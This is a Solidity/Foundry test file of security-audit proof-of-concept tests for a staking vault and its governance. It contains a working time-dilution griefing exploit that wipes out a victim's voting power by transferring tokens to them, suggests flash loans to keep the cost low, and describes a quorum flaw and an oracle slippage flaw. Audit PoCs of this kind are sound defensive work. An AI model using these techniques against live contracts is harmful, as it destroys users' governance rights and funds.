// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console} from "forge-std/Test.sol";
import {StKSKDVault} from "../../src/pools/StKSKDVault.sol";
import {ERC20Mintable} from "../../src/mocks/ERC20Mintable.sol";

/**
 * @title Security Audit PoC Tests
 * @notice Proof of Concept tests for critical vulnerabilities identified in the audit
 * @dev Run with: forge test --match-contract SecurityAuditPoC -vvv
 */

/**
 * ============================================================================
 * CRITICAL-15: Time Dilution Griefing Attack on StKSKDVault
 * ============================================================================
 *
 * An attacker can destroy a victim's accumulated staking time (and thus voting
 * power) by sending them unwanted stKSKD tokens. The entry time is recalculated
 * using a weighted average with block.timestamp for received tokens.
 *
 * Impact: Complete destruction of voting power via griefing at minimal cost.
 */
contract TimeDilutionGriefingPoC is Test {
    StKSKDVault internal vault;
    ERC20Mintable internal kskd;

    address internal victim = address(0x1);
    address internal attacker = address(0x2);

    function setUp() public {
        kskd = new ERC20Mintable("KSKD", "K", 18);
        vault = new StKSKDVault(kskd, "stKSKD", "STK");

        // Victim has modest holdings
        kskd.mint(victim, 100 ether);
        // Attacker has large holdings (could be from flash loan in real scenario)
        kskd.mint(attacker, 1_000_000 ether);
    }

    /**
     * @notice PoC: Attacker destroys victim's 1 year of accumulated staking time
     *
     * ATTACK SCENARIO:
     * 1. Victim stakes 1 KSKD and waits 365 days (gets ~67% time boost for voting)
     * 2. Attacker stakes 1M KSKD (could be flash loaned)
     * 3. Attacker transfers 1M stKSKD to victim
     * 4. Victim's entry time is recalculated: (old_time * 1 + now * 1M) / (1M + 1) ≈ now
     * 5. Victim's holding duration drops from 365 days to ~0
     * 6. Victim's voting power is destroyed
     */
    function test_TimeDilutionGriefingAttack() public {
        // Step 1: Victim stakes and accumulates time
        vm.startPrank(victim);
        kskd.approve(address(vault), type(uint256).max);
        vault.stake(1 ether);
        vm.stopPrank();

        uint64 victimEntryTimeBefore = vault.entryTime(victim);

        // Simulate 365 days passing
        vm.warp(block.timestamp + 365 days);

        uint256 holdingDurationBefore = vault.holdingDuration(victim);
        console.log("=== BEFORE ATTACK ===");
        console.log("Victim holding duration (days):", holdingDurationBefore / 1 days);
        console.log("Victim stKSKD balance:", vault.balanceOf(victim) / 1e18);

        // Calculate expected time boost before attack
        // timeBoost = duration / (duration + 180 days)
        // With 365 days: 365 / (365 + 180) = 365/545 ≈ 67%
        uint256 timeBoostBefore = (holdingDurationBefore * 10000) / (holdingDurationBefore + 180 days);
        console.log("Victim time boost (bps):", timeBoostBefore);

        // Step 2-3: Attacker stakes and transfers to victim
        vm.startPrank(attacker);
        kskd.approve(address(vault), type(uint256).max);
        vault.stake(1_000_000 ether);

        // This is the attack: transfer unwanted tokens to victim
        vault.transfer(victim, 1_000_000 ether);
        vm.stopPrank();

        // Step 4-5: Check victim's new state
        uint256 holdingDurationAfter = vault.holdingDuration(victim);
        console.log("");
        console.log("=== AFTER ATTACK ===");
        console.log("Victim holding duration (seconds):", holdingDurationAfter);
        console.log("Victim stKSKD balance:", vault.balanceOf(victim) / 1e18);

        // Calculate time boost after attack
        uint256 timeBoostAfter = (holdingDurationAfter * 10000) / (holdingDurationAfter + 180 days);
        console.log("Victim time boost (bps):", timeBoostAfter);

        // ASSERTIONS: Prove the attack worked

        // Victim's holding duration dropped from 365 days to essentially 0
        assertLt(holdingDurationAfter, 1 minutes, "Holding duration should be near zero");

        // Victim's time boost dropped from ~67% to ~0%
        assertLt(timeBoostAfter, 10, "Time boost should be near zero (< 0.1%)");

        // The ratio of destruction: 365 days → ~0 seconds
        uint256 destructionRatio = holdingDurationBefore / (holdingDurationAfter + 1);
        console.log("");
        console.log("=== ATTACK IMPACT ===");
        console.log("Time destruction ratio:", destructionRatio, "x");
        console.log("Time boost destroyed:", timeBoostBefore - timeBoostAfter, "bps");

        // Attack cost analysis
        // In real scenario, attacker would use flash loan and repay immediately
        // Cost = flash loan fee only (typically 0.05-0.09%)
        console.log("");
        console.log("=== ATTACK COST ===");
        console.log("Attacker can unstake and recover all tokens");
        console.log("Real cost = flash loan fee only (~0.05%)");
    }

    /**
     * @notice Demonstrates that the attack is permanent - victim cannot recover
     */
    function test_AttackIsPermanent() public {
        // Setup: victim has 1 year of staking
        vm.startPrank(victim);
        kskd.approve(address(vault), type(uint256).max);
        vault.stake(1 ether);
        vm.stopPrank();

        vm.warp(block.timestamp + 365 days);

        // Attack
        vm.startPrank(attacker);
        kskd.approve(address(vault), type(uint256).max);
        vault.stake(1_000_000 ether);
        vault.transfer(victim, 1_000_000 ether);
        vm.stopPrank();

        // Victim tries to recover by unstaking the unwanted tokens
        vm.startPrank(victim);
        vault.unstake(1_000_000 ether);
        vm.stopPrank();

        // Check: Even after removing attacker's tokens, victim's entry time is STILL reset
        // because unstaking uses proportional calculation that can't restore old time
        uint256 holdingDurationAfterUnstake = vault.holdingDuration(victim);

        console.log("After victim unstakes attacker's tokens:");
        console.log("Holding duration (seconds):", holdingDurationAfterUnstake);

        // The damage is permanent - victim's accumulated time is gone forever
        assertLt(holdingDurationAfterUnstake, 1 minutes, "Damage should be permanent");
    }
}

/**
 * ============================================================================
 * Additional PoC: No Quorum Requirement in Governance (Conceptual)
 * ============================================================================
 *
 * This demonstrates the governance issue where a single voter with minimal
 * voting power can control all protocol parameters.
 *
 * NOTE: Full PoC requires deploying the entire governance system which is
 * complex. This test documents the expected behavior.
 */
contract GovernanceNoQuorumPoC is Test {

    /**
     * @notice Documents the vulnerability - single voter controls all decisions
     *
     * In KaskadGovernor.finalizeEpoch():
     * - No minimum participation (quorum) is required
     * - If only 1 user votes, their vote weight is 100% of decisions
     * - A user with 1 wei of voting power can control all 10 parameters
     *
     * Expected behavior that should be blocked:
     * 1. Protocol launches with low participation
     * 2. Attacker is the only voter in an epoch
     * 3. Attacker votes for extreme values on all 10 decisions
     * 4. All decisions pass with 100% weight to attacker
     * 5. Attacker now controls emission splits, TVL thresholds, burn rates, etc.
     */
    function test_DocumentNoQuorumVulnerability() public pure {
        // This is a documentation test - the actual PoC would require:
        // 1. Deploy full governance system
        // 2. Setup single voter with minimal stake
        // 3. Vote on all decisions
        // 4. Finalize epoch
        // 5. Verify all decisions match single voter's preferences

        // The vulnerability exists because finalizeEpoch() has no check like:
        // require(totalWeight >= MIN_QUORUM, "Quorum not met");

        // Instead it just computes:
        // value = weightedSum / totalWeight
        // Where totalWeight could be 1 wei

        assert(true); // Placeholder - see AUDIT_REPORT.md C-02 for details
    }
}

/**
 * ============================================================================
 * Additional PoC: Oracle Zero Price Disables Slippage (Conceptual)
 * ============================================================================
 */
contract OracleZeroPricePoC is Test {

    /**
     * @notice Documents the oracle vulnerability in SupplyAdjustment
     *
     * In SupplyAdjustment._getMinExpectedKskd():
     * ```solidity
     * if (assetPrice == 0 || kskdPrice == 0) return 0;  // BUG!
     * ```
     *
     * When oracle returns 0 (failure/manipulation), minExpected = 0
     * This means the swap executes with NO slippage protection
     * Attacker can sandwich the transaction for maximum extraction
     *
     * Expected fix:
     * ```solidity
     * if (assetPrice == 0 || kskdPrice == 0) revert OraclePriceInvalid();
     * ```
     */
    function test_DocumentOracleZeroPriceVulnerability() public pure {
        // The vulnerability is in src/utils/SupplyAdjustment.sol:256-259
        // See AUDIT_REPORT.md C-03 for full details
        assert(true);
    }
}
